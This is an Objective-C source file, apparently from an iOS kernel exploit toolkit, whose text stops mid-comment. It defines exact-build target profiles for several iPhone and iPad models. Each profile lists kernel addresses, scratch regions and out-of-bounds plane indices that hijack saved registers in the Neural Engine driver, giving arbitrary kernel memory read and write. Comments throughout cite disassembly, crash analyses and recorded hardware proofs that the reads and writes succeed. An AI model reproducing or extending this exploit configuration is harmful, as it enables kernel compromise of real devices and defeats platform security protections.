#import "target_profile.h"

#import "krw.h"

// Exact-build profiles only. A new entry is generated and validated off-device;
// the app never guesses kernel addresses on an unknown target.
static const KRWTargetProfile kProfiles[] = {
    {
        .identifier = "ipad16,1-24B156",
        .machine = "iPad16,1",
        .build = "24B156",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityNoTargetZero |
            KRWCapabilityValidatedHWXCarriers |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        .imageSize = 0x45a8000ULL,
        .traceRingBase = 0xfffffff00b56e790ULL,
        .traceRingCounter = 0xfffffff00b586790ULL,
        .scratchBase = 0xfffffff00b583790ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a840000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffff00b39c0f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00b42a650ULL,
        .hostVMInfo64Size = 0x1a0,
        // host_statistics64 flavor 3/count 4 selects slot 7. Flavor 5/count
        // 12 selects slot 2 and observes slot 7's backing-pointer field.
        .bulkReadControlBase = 0xfffffff00b39c1e0ULL,
        .bulkReadDataBase = 0xfffffff00b42a8ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00b39c118ULL,
        .bulkReadAckDataBase = 0xfffffff00b42a7f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        .hwxCPUSubtype = 7,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 91,
        .writeHighPlane = 92,
        // H16 populateBindIO reads this range before processing the live bind.
        // IDA resolves its strict index check at 0xfffffff008cbeca8; publish
        // the bounded type-10 sentinel instead of relying on stale scratch.
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "2b75edc7f48c90260ede274c2934d835d4e3f9b918fd11e82a9aca9c5af44d63",
        .zeroMapCount = 1,
    },
    {
        .identifier = "iphone12,1-24B156",
        .machine = "iPhone12,1",
        .build = "24B156",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityValidatedHWXCarriers |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        .imageSize = 0x3fe8000ULL,
        .traceRingBase = 0xfffffff00afb3190ULL,
        .traceRingCounter = 0xfffffff00afcb190ULL,
        // Exact-build kernel __DATA,__bss ends at 0xfffffff00ad9cdb8 while
        // its writable segment ends at 0xfffffff00ada0000.  Use the final
        // page-aligned 0x3000 bytes of that linker padding.  The graphics
        // trace tail and the apparent gap at 0xfffffff00ad80240 are live
        // indexed storage and cannot retain a forged context across a load.
        .scratchBase = 0xfffffff00ad9d000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a1a4000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffff00acd00f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00ad5d650ULL,
        .hostVMInfo64Size = 0x1a0,
        // The 24B156 H12 kernel uses the same slot contract as iPad16,1,
        // with independently resolved table and backing-store addresses.
        .bulkReadControlBase = 0xfffffff00acd01e0ULL,
        .bulkReadDataBase = 0xfffffff00ad5d8ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00acd0118ULL,
        .bulkReadAckDataBase = 0xfffffff00ad5d7f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        // The PlanarMap helper's immediate frame has x27 at planes 87/88,
        // but restoring it there is too early. The enclosing consumer frame
        // preserves x27 at 235/236 and x19 at 251/252 until the result path.
        .readPostObjectLinkOffset = 0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        // Stock iPhone12,1 H12 sidecars use HWX subtype 3. Both the read and
        // zero carriers are derived from the exact device-native H12 compiler
        // artifact; the remaining write carriers are retargeted after hashing.
        .hwxCPUSubtype = 3,
        .readTemplate = "read_h12_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "d877368e572f5f2fb95f4a4597ad199b2cae84e4f7d574418e3272fc045bd20b",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        // IDA resolves the H11 bind walk at 0xfffffff00896f01c and its loop
        // limit reload at 0xfffffff00896f38c. With procedure+0xa0 pinned to
        // one, only sentinel slot zero is reachable. The prior index-two
        // panic was a transient-zero corruption of that count, not a need to
        // grow the bounded vector.
        .writeLowPlane = 91,
        .writeHighPlane = 92,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h12_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "f2bd0dbb4838a10763c8ba381cbedc551528b7c7dc40f285e0e1fd6e2fad16dc",
        .zeroMapCount = 1,
    },
    {
        // iPhone 11 Pro (d421ap). Addresses come from its exact 24B156
        // kernelcache; the bulk-cache slots are the only inferred fields.
        .identifier = "iphone12,3-24B156",
        .machine = "iPhone12,3",
        .build = "24B156",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityValidatedHWXCarriers |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        .imageSize = 0x3ff8000ULL,
        .traceRingBase = 0xfffffff00afc3510ULL,
        .traceRingCounter = 0xfffffff00afdb510ULL,
        .scratchBase = 0xfffffff00adad000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a1b4000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffff00ace00f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00ad6d650ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffff00ace01e0ULL,
        .bulkReadDataBase = 0xfffffff00ad6d8ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00ace0118ULL,
        .bulkReadAckDataBase = 0xfffffff00ad6d7f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        .hwxCPUSubtype = 3,
        .readTemplate = "read_h12_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "d877368e572f5f2fb95f4a4597ad199b2cae84e4f7d574418e3272fc045bd20b",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 91,
        .writeHighPlane = 92,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h12_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "f2bd0dbb4838a10763c8ba381cbedc551528b7c7dc40f285e0e1fd6e2fad16dc",
        .zeroMapCount = 1,
    },
    {
        // iPhone 11 Pro (d421ap) on 27.0.1.  Every kernel address comes from
        // the exact 24A446 kernelcache.release.iphone12 fileset; the bulk
        // cache slots are the only inferred fields.  The ANE driver is the
        // same 10.19.6 binary as iPhone12,8/24A446 -- its __TEXT_EXEC is the
        // same size and compares equal once PC-relative page immediates are
        // normalized -- so the H12 carriers and sink planes transfer.
        // Offsets-verified: not yet exercised on an iPhone12,3 on 24A446.
        .identifier = "iphone12,3-24A446",
        .machine = "iPhone12,3",
        .build = "24A446",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            /* KRWCapabilityNeighborPreserving IS NOT ADVERTISED HERE.
             * Withdrawn 2026-12-28, having been advertised since the row was
             * written.  This row sets zeroViaReadSinkBias = 0xa0, so a
             * requested zero is issued as `str xzr,[x26,#0xa0]` and the same
             * function's `str w0,[x26,#0xa8]` / `str w9,[x26,#0xac]` land on
             * T+0x08.  cleanWriteAtAddress reserves that qword as a guard and
             * repairs it -- EXCEPT where the guard held zero BEFORE the store,
             * which the skip at krw.m:7443 takes deliberately to save one
             * store and one 18 s verify read.  On that path the collateral
             * stays put and the neighbour is NOT preserved:
             *   CLEAN_WRITE PROGRESS phase=guard-skipped reason=guard-held-zero
             *   KRW_API kwritebuf PASS ... neighbors_restored=0
             * observed together on iPhone12,3 / 24A446, 2026-12-28.
             *
             * THE SKIP IS CORRECT; THE ADVERTISEMENT WAS NOT.  Failing the
             * call instead (code 76 on _sinkZeroIssued && !neighborsRestored)
             * was considered and REJECTED: it turns that same run's third
             * kwritebuf into a FAIL and regresses a passing liveness proof, in
             * order to report dirt that the code 83 gate (krw.m:2985) already
             * confines to the scratch window this row owns.  Dropping the
             * promise costs nothing and is true.
             *
             * This corrects a header promise, not a live caller: krw.h:29 is
             * the only other mention of the bit in the tree, and nothing reads
             * it.  Grant it back only to a row whose zero route does not
             * displace a neighbour -- never because a run looked clean, since
             * the skip path never reads the guard back to find out. */
            /* EARNED ON HARDWARE 2026-12-27: `KRW PROOF PASS total_ms=849133`
             * on iPhone12,3 / 27.0.1 / 24A446 -- kreadbuf on kernel text,
             * kwritebuf over a thirteen-byte span, the lowering through the
             * read sink, and a byte-for-byte envelope restore.  Until this bit
             * was granted the row refused to issue any carrier without
             * krw-bringup.plist in the app's Documents (krw.m:1540); it now
             * runs from a tap, with no file placed on the device. */
            KRWCapabilityValidatedHWXCarriers |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        // __LINKINFO begins at 0xfffffff00afc0000.
        .imageSize = 0x3fb4000ULL,
        // IOMobileGraphicsFamily __DATA is 0xfffffff00af79fd8; the ring and
        // its counter keep the +0x4a28 / +0x1ca28 offsets, the same
        // convention as the runtime-validated iPhone12,3 24B156 row.
        .traceRingBase = 0xfffffff00af7ea00ULL,
        .traceRingCounter = 0xfffffff00af96a00ULL,
        // Exact-build kernel __DATA,__bss ends at 0xfffffff00ad68cc8 while
        // its writable segment ends at 0xfffffff00ad6c000.  Use the final
        // page-aligned 0x3000 bytes of that linker padding.
        .scratchBase = 0xfffffff00ad69000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a174000ULL,
        .textExecProbeSize = 0x100000ULL,
        // host_statistics64 cache table at 0xfffffff00ac9c0c8, stride 0x28,
        // resolved from the ADRP/ADD pair at 0xfffffff00a1be624.  Entry 1
        // (HOST_VM_INFO64) backs onto 0xfffffff00ad29650, which is both the
        // ADRP/ADD target at 0xfffffff00a1be608 plus eight and this image's
        // __bss base 0xfffffff00ad29000 plus the shared H12 0x650 offset.
        .hostVMInfo64ControlBase = 0xfffffff00ac9c0f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00ad29650ULL,
        .hostVMInfo64Size = 0x1a0,
        // Flavor 3 selects table index 7; flavor 5 selects index 2.
        .bulkReadControlBase = 0xfffffff00ac9c1e0ULL,
        .bulkReadDataBase = 0xfffffff00ad298ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00ac9c118ULL,
        .bulkReadAckDataBase = 0xfffffff00ad297f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        // NOT iPhone12,1's pair.  That row is 24B156 / ANE 10.102.4 and this
        // one is 24A446 / 10.19.6; the sink pair is per-kext.  Carrying the
        // claim that they are interchangeable is what put 235/236 here.
        /* 10.19.6 dereferences the forged read context's post-object link
         * at +0x2710 and 10.102.4 does not have the field at all.  Scanning
         * both ANE kexts' __TEXT_EXEC for `ldr x?,[x?,#0x2710]` gives 42 such
         * loads on 24A446 and ZERO on 24B156, so a row derived from the
         * 24B156 layout inherits a 0 here and the kext then walks a NULL.
         * That is exactly what happened on an iPhone12,3 on 2026-12-27:
         * WRITE VERIFY reported STORES, EXACT_SCRATCH and READ_SETUP both
         * reached READY, and the first kread64 panicked at
         * 0xfffffff00894fc2c -- `ldr x0,[x19,#0x2710]` returning 0, then
         * `ldr w8,[x0,#0x48]` with far=0x48, x19 the forged context.  Every
         * other 24A-era row in this table already carries 0x2710
         * (iphone19,2-24A446, iphone19,4-24A94425); the field is gone again by
         * 24B156 and 24C65.  It is not Duo-specific -- it is 24A-era.
         * READ_SETUP writes aux here and the envelope at +0x2718; on the H12
         * route aux is relay+0x28, so the kext's `ldr w8,[x0,#0x48]` lands on
         * relay+0x70, the gate word H12_COUNT already reports. */
        .readPostObjectLinkOffset = 0x2710,
        /* Saved x26, not the saved x27 these rows inherited from 24B156.
         * The read sink pair picks which saved register of the consumer's
         * frame the out-of-bounds plane id overwrites, and the two kexts
         * restore the result pointer they store the halves through from
         * different registers -- the same per-kext split as the max store:
         *     10.102.4 / 24B156  str w9,[x27,#0x48]  0xfffffff0089414dc
         *     10.19.6  / 24A446  str w9,[x26,#0x48]  0xfffffff00894fc78
         * Both kexts carry the same thirteen paired +0x48/+0x90 result stores
         * and differ in the register of exactly that one; every other pair
         * uses the identical register in both.  Both consumer prologues are
         * identical (stp x28,x27,[sp,#-0x60]! down to x20/x19, sub sp,#0x1f0),
         * so saved x27 is at frame+0x198 and saved x26 at frame+0x1a0 -- two
         * plane ids apart.  Hence 235 -> x27 and 237 -> x26.  Saved x19 at
         * frame+0x1d8 is plane 251, which is what readContextLowPlane has
         * always been, so the arithmetic checks out against a known-good pair.
         * WHAT THIS FIXES: with 235/236 a device run on 2026-12-27 reached
         * kread64 with no panic, the carrier took the pinned post-store
         * refusal (ANE 53, underlying 1, stage 4), and the relay was untouched
         * -- observed == baseline at +0x48/+0x90, so the result store landed
         * on x27, a register this kext never reloads the sink from.
         * PROVEN ON HARDWARE 2026-12-27 at 237/238: kread64 returned real
         * kernel text and the full proof passed, which is what granted
         * iphone12,3-24A446 KRWCapabilityValidatedHWXCarriers. */
                /* THE NATIVE ZERO CARRIER DOES NOT STORE ON ANE 10.19.6, so a requested
         * zero is issued through the read carrier's own
         * `str xzr,[x26,#0xa0]` instead -- already listed in krw.m as one of
         * the six qwords that carrier touches -- by biasing the forged sink
         * down 0xa0.  No new plane, register or template: the sink pair below
         * is the one proven on hardware.
         *
         * WHY NOT REPAIR THE NATIVE CARRIER.  Its plane pair 105/106 is right
         * on both kexts.  The out-of-bounds store is `str w16,[x1]` with
         * `x1 = parser_sp + 0xfc + plane*4`, byte-identical in both, and the
         * parser prologue (`sub sp,sp,#0x250`, `stp x29,x30,[sp,#0x50]`) is
         * 9/9 identical words, so 105/106 lands on the parser's saved x29 in
         * both and `stur xzr,[x29,#-0x80]` is the store in both -- all seven
         * such instructions in each kext pair 1:1 and all fourteen use x29.
         * What differs is whether that store is REACHED.  It sits inside the
         * per-record loop behind a predicate; 10.102.4 gates it with
         *     ldrb w12,[x12] ; and w11,w11,w12 ; tbz w11,#0
         * where the extra AND carries a per-kind override that forces the
         * branch for kind-1 records regardless of the gate byte, and 10.19.6
         * has no counterpart -- it reuses w11 as the record pointer, so the
         * switch result cannot survive into the predicate.  The max store, by
         * contrast, sits OUTSIDE that loop and is reached even with an empty
         * record list, which is exactly why every raise works on this build
         * and every lowering fails.  Nothing in an HWX can supply the missing
         * instruction.
         *
         * WHAT THIS TOUCHES, relative to the cleared qword T: T-0xa0, T-0x98
         * (raised to a sentinel to satisfy the one guard that is not ours),
         * T-0x58, T-0x10, T+0x08 and T+0x20, from the same six-qword set the
         * read path already snapshots and restores around the relay.
         * NOT YET PROVEN ON HARDWARE: ZERO_PROBE decides it. */
        /* ANE 10.19.6 answers every max load accepted-unpinned, never with the
         * pinned post-store refusal the carriers were built against: 285 of 285
         * in the 2026-12-27 passing run.  The store lands regardless, which
         * that run proves end to end.  This is a fact about the kext, so it
         * holds for both A13 rows on this build. */
        .cleanLoadIsPinnedOutcome = 1,
        .zeroViaReadSinkBias = 0xa0,
.readSinkLowPlane = 237,
        .readSinkHighPlane = 238,
        .hwxCPUSubtype = 3,
        .readTemplate = "read_h12_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "d877368e572f5f2fb95f4a4597ad199b2cae84e4f7d574418e3272fc045bd20b",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        /* Plane 93/94, not the 91/92 these rows were first given.  The pair
         * selects WHICH saved register of the HWX parser's frame the
         * out-of-bounds plane id overwrites, and the two kexts restore their
         * max-store pointer from different registers:
         *     24B156 / 10.102.4  0xfffffff008943a68  ldr x8,[x25] ... str x8,[x25]
         *     24A446 / 10.19.6   0xfffffff00895253c  ldr x8,[x24] ... str x8,[x24]
         * The parser prologue puts saved x25 at F+0x18 and saved x24 at F+0x20
         * (stp x26,x25,[sp,#0x10] / stp x24,x23,[sp,#0x20] after
         * stp x28,x27,[sp,#-0x60]!, with F = parser_sp + 0x250), and the plane
         * lands at parser_sp + 0xfc + plane*4.  So plane 91 -> F+0x18 = saved
         * x25 and plane 93 -> F+0x20 = saved x24.  91/92 is therefore correct
         * for 10.102.4 and wrong for 10.19.6: copied onto this row it aimed the
         * target address at a register this build's max store never reads,
         * while corrupting one it uses live.  93/94 is already what the
         * iPhone19,x rows on this same kext family ship.
         * THE CARRIER BODY IS NOT THE PROBLEM, which an earlier revision of
         * this comment got wrong at length.  A device probe on 2026-12-27
         * issued this exact write_max_template with the READ carrier's in-range
         * sink planes 235/236 substituted for the write pair, so the kext
         * parsed and walked the real body with no out-of-bounds store: it did
         * not panic, and colorOperationGraph logged "Num root nodes 13" five
         * times for it (against 11 for the zero carrier).  The
         * 13 roots that appear in the panic register set as x22 == x23 == 0xd
         * are therefore a normal walk this kext completes, not an overrun, and
         * the seed/capacity reading built on them is withdrawn.  The carrier
         * was rejected after the store, which is the designed outcome on a
         * zeroMapCount == 1 row -- krw.m calls expectedFailResult for exactly
         * that -- so "loaded=0" in the probe log is a pass, not a failure.
         * The store is still a MAX, not an assignment:
         *     0xfffffff00895253c  ldr  x8, [x24]        ; *target
         *     0xfffffff008952540  ldr  x9, [x19, #0x1f0] ; the carried value
         *     0xfffffff008952548  csel x8, x8, x9, hi
         *     0xfffffff00895254c  str  x8, [x24]
         * so a value only lands where the target holds something smaller.
         * krw.m composes around that by zeroing first: bootstrapWrite64AtAddress
         * runs zero64AtAddress (plane 105/106 -> saved x29, hence the 0x80 bias
         * from 0xfffffff008952494 stur xzr,[x29,#-0x80]) and only then
         * write64MaxAtAddress.  procObj+0x1f0 is the last member the procedure
         * constructor zero-initialises (0xfffffff00895ed84), so the value has
         * to come from the carrier: write_max_template supplies it with one
         * op=1 host-only value record per procedure, at rt+0x0c64, rt+0x1c8c
         * and rt+0x2a6c.
         * NOT YET PROVEN ON HARDWARE: no run has issued this carrier at 93/94
         * and read the target back.  Until one does, the row stays without
         * KRWCapabilityValidatedHWXCarriers. */
        .writeLowPlane = 93,
        .writeHighPlane = 94,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h12_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "f2bd0dbb4838a10763c8ba381cbedc551528b7c7dc40f285e0e1fd6e2fad16dc",
        .zeroMapCount = 1,
    },
    {
        // A13 (iPhone12,8) on 27.2.1.  The exact-build ANE driver is
        // byte-identical to iPhone12,1/24B156, so the carriers and sink
        // planes below are the runtime-validated H12 set.  Kernel addresses
        // are derived from the raw 24B156 iPhone12,8 kernelcache.
        .identifier = "iphone12,8-24B156",
        .machine = "iPhone12,8",
        .build = "24B156",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            // The only row with a recorded KRW_API BULK_PROBE PASS.
            KRWCapabilityAcknowledgedBulkSession |
            KRWCapabilityValidatedHWXCarriers |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        // __LINKINFO begins at 0xfffffff00af5c000, the same measured image
        // boundary convention as the 24A446 profile below.
        .imageSize = 0x3f50000ULL,
        // The ring itself is never dereferenced on H12; these are writable
        // __bss padding words just before the scratch window, and the
        // counter deliberately sits below scratchBase so a read setup does
        // not clobber the forged context.
        .traceRingBase = 0xfffffff00ad04e00ULL,
        .traceRingCounter = 0xfffffff00ad04f00ULL,
        // Exact-build kernel __DATA,__bss ends at 0xfffffff00ad04db8 while
        // its writable segment ends at 0xfffffff00ad08000.  Use the final
        // page-aligned 0x3000 bytes of that linker padding.
        .scratchBase = 0xfffffff00ad05000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a110000ULL,
        .textExecProbeSize = 0x100000ULL,
        // host_statistics64 cache table at 0xfffffff00ac380c8, stride 0x28.
        // Entry 1 (HOST_VM_INFO64) points at 0xfffffff00acc5650; the table
        // fixups give the same flavor-3 and flavor-5 bulk entries as 24B156.
        .hostVMInfo64ControlBase = 0xfffffff00ac380f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00acc5650ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffff00ac381e0ULL,
        // The flavor-3/5 chained fixups resolve against the fileset image
        // base 0xfffffff007004000, 0x8000 below the kernel __TEXT vmaddr.
        .bulkReadDataBase = 0xfffffff00acc58ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00ac38118ULL,
        .bulkReadAckDataBase = 0xfffffff00acc57f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        .hwxCPUSubtype = 3,
        .readTemplate = "read_h12_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "d877368e572f5f2fb95f4a4597ad199b2cae84e4f7d574418e3272fc045bd20b",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 91,
        .writeHighPlane = 92,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h12_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "f2bd0dbb4838a10763c8ba381cbedc551528b7c7dc40f285e0e1fd6e2fad16dc",
        .zeroMapCount = 1,
    },
    {
        // A13 (iPhone12,8). Same H12 ANE generation as iPhone12,1; all
        // offsets below are derived from the exact raw 24A446 kernelcache.
        .identifier = "iphone12,8-24A446",
        .machine = "iPhone12,8",
        .build = "24A446",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            /* KRWCapabilityNeighborPreserving IS NOT ADVERTISED HERE.
             * Withdrawn 2026-12-28, having been advertised since the row was
             * written.  This row sets zeroViaReadSinkBias = 0xa0, so a
             * requested zero is issued as `str xzr,[x26,#0xa0]` and the same
             * function's `str w0,[x26,#0xa8]` / `str w9,[x26,#0xac]` land on
             * T+0x08.  cleanWriteAtAddress reserves that qword as a guard and
             * repairs it -- EXCEPT where the guard held zero BEFORE the store,
             * which the skip at krw.m:7443 takes deliberately to save one
             * store and one 18 s verify read.  On that path the collateral
             * stays put and the neighbour is NOT preserved:
             *   CLEAN_WRITE PROGRESS phase=guard-skipped reason=guard-held-zero
             *   KRW_API kwritebuf PASS ... neighbors_restored=0
             * observed together on iPhone12,3 / 24A446, 2026-12-28.
             *
             * THE SKIP IS CORRECT; THE ADVERTISEMENT WAS NOT.  Failing the
             * call instead (code 76 on _sinkZeroIssued && !neighborsRestored)
             * was considered and REJECTED: it turns that same run's third
             * kwritebuf into a FAIL and regresses a passing liveness proof, in
             * order to report dirt that the code 83 gate (krw.m:2985) already
             * confines to the scratch window this row owns.  Dropping the
             * promise costs nothing and is true.
             *
             * This corrects a header promise, not a live caller: krw.h:29 is
             * the only other mention of the bit in the tree, and nothing reads
             * it.  Grant it back only to a row whose zero route does not
             * displace a neighbour -- never because a run looked clean, since
             * the skip path never reads the guard back to find out. */
            KRWCapabilityValidatedHWXCarriers |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        .imageSize = 0x3f0c000ULL,
        .traceRingBase = 0xfffffff00aed8b80ULL,
        .traceRingCounter = 0xfffffff00aef0b80ULL,
        // Exact-build kernel __DATA,__bss ends at 0xfffffff00acc4cc8 while
        // its writable segment ends at 0xfffffff00acc8000.  Use the final
        // page-aligned 0x3000 bytes of that linker padding.
        .scratchBase = 0xfffffff00acc5000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a0d4000ULL,
        .textExecProbeSize = 0x100000ULL,
        // host_statistics64 cache table is at 0xfffffff00abf80c8, stride
        // 0x28, resolved from the ADRP/ADD pair at 0xfffffff00a11e624.
        // Entry 1 (HOST_VM_INFO64) backs onto 0xfffffff00ac85650: the
        // ADRP/ADD at 0xfffffff00a11e608 resolves to 0xfffffff00ac85648
        // (the lock word) and this image's __bss base 0xfffffff00ac85000
        // plus the shared H12 0x650 offset gives the same address.  The
        // three data bases previously sat 0x8000 higher, which is this
        // fileset's image base (0xfffffff007004000) confused with the
        // kernel __TEXT vmaddr; nothing in the first 0x9000 of __bss
        // references 0xfffffff00ac8d6xx.
        .hostVMInfo64ControlBase = 0xfffffff00abf80f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00ac85650ULL,
        .hostVMInfo64Size = 0x1a0,
        // Flavor 3 selects table index 7; flavor 5 selects index 2.  Both
        // are confirmed in this kernel's host_statistics64 dispatch.
        .bulkReadControlBase = 0xfffffff00abf81e0ULL,
        .bulkReadDataBase = 0xfffffff00ac858ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00abf8118ULL,
        .bulkReadAckDataBase = 0xfffffff00ac857f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        // NOT iPhone12,1's pair.  That row is 24B156 / ANE 10.102.4 and this
        // one is 24A446 / 10.19.6; the sink pair is per-kext.  Carrying the
        // claim that they are interchangeable is what put 235/236 here.
        /* 10.19.6 dereferences the forged read context's post-object link
         * at +0x2710 and 10.102.4 does not have the field at all.  Scanning
         * both ANE kexts' __TEXT_EXEC for `ldr x?,[x?,#0x2710]` gives 42 such
